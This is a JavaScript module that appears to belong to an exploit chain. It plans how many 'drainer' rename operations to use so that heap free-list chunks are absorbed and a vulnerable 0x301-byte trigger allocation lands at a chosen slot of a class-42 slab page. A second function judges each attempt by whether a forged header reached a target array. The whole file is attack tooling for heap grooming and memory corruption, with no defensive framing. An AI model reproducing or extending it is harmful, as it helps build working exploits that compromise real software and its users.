/*
 * Drain composition for the solver wave's class-42 free-chunk sweep.
 *
 * The solver builds page P and needs the trigger's 0x301 scratch to be the fifth chunk of P's
 * class-42 slab, so d = 0x1000 - 4 * 0x330 = 0x340. The free list holds f chunks before the
 * wave, and the guards are served from them instead of carving P. f cannot be read over IPC
 * (ALLOC-15: c5 cannot see slab carves; no command exposes the slab list), so the wave adds
 * "drainer" renames whose chunks absorb the free list, then walks f UP from 0: f = 0 is the
 * only value whose geometry the aim assumes (WAVE-23), and a miss at f = 0 means the free
 * list outlasted the drainers, so the next attempt absorbs one chunk more. Starting at the
 * maximum walked the other way, and it gave the one attempt that owns the released page P to
 * the least likely f.
 *
 * This module is pure arithmetic: no runtime binding, so the host test can replay every f
 * without a console.
 */

/* The class-42 stride: five chunks per 0x1000 page, the last 0x10 bytes unusable. */
export const DRAIN_CHUNK_BYTES = 0x330;
/* The sweep's upper bound. Four armed drainers cover it: three long and one short. */
export const DRAIN_MAX_F = 6;
/* A long rename holds two class-42 chunks: both 0x301 normalized paths. */
export const DRAIN_CHUNKS_PER_LONG = 2;
/*
 * A short rename holds one: its source normalizes to 0x301, but a destination below 0x2FF
 * copies into class 41 and leaves the class-42 free list alone.
 */
export const DRAIN_CHUNKS_PER_SHORT = 1;
/* The guards the solver wave always fires: two renames, four class-42 chunks, chunk 0 to 3. */
export const SWEEP_GUARD_WORKERS = 2;
export const SWEEP_GUARD_CHUNKS = SWEEP_GUARD_WORKERS * DRAIN_CHUNKS_PER_LONG;

/**
 * Plan the drainer mix that absorbs exactly `f` class-42 chunks.
 *
 * An even f needs f/2 long drainers. An odd f needs (f-1)/2 long drainers plus one short one,
 * because a long drainer cannot take a single chunk.
 *
 * @param {number} f Free class-42 chunks to absorb, 0..DRAIN_MAX_F.
 * @returns {{ok: true, f: number, longDrainers: number, shortDrainers: number,
 *     totalDrainChunks: number, totalWorkers: number} |
 *     {ok: false, error: string}}
 */
export function planDrainComposition(f) {
    if (!Number.isInteger(f) || f < 0) {
        return {ok: false, error: "f must be a non-negative integer"};
    }

    if (f > DRAIN_MAX_F) {
        return {ok: false, error: "f " + f + " is above the drain maximum " + DRAIN_MAX_F};
    }

    const longDrainers = Math.floor(f / DRAIN_CHUNKS_PER_LONG);
    const shortDrainers = f % DRAIN_CHUNKS_PER_LONG;
    const totalDrainChunks = longDrainers * DRAIN_CHUNKS_PER_LONG +
        shortDrainers * DRAIN_CHUNKS_PER_SHORT;

    return {
        ok: true,
        f: f,
        longDrainers: longDrainers,
        shortDrainers: shortDrainers,
        totalDrainChunks: totalDrainChunks,
        totalWorkers: longDrainers + shortDrainers + SWEEP_GUARD_WORKERS
    };
}

/**
 * Decide what one sweep attempt proved, and whether the walk continues.
 *
 * The readback is the only verdict: an alias means the header reached the target array. A
 * clean miss with every expected handler parked means the free list was longer than this f
 * absorbed, so the next attempt drains one chunk more. A miss with handlers still missing
 * means the parking itself failed; there is budget for one more try at the same f when the
 * caller leaves a retry.
 *
 * @param {{readback: string, parkedCount: number, expectedParked: number,
 *     retriesLeft: number}} result Attempt witness.
 * @returns {{action: "success" | "advance" | "retry" | "abort", reason: string}}
 */
export function decideSweepAction({readback, parkedCount, expectedParked, retriesLeft}) {
    if (readback === "aliased") {
        return {action: "success", reason: "the forged header reached the target array"};
    }

    if (readback !== "original") {
        return {action: "abort", reason: "readback " + readback + " cannot be judged"};
    }

    if (parkedCount >= expectedParked) {
        return {action: "advance", reason: "every expected handler parked; the free list outlasted the drainers"};
    }

    if (retriesLeft > 0) {
        return {action: "retry", reason: "parking came short of the expected handlers"};
    }

    return {action: "advance", reason: "parking came short and no retry is budgeted"};
}
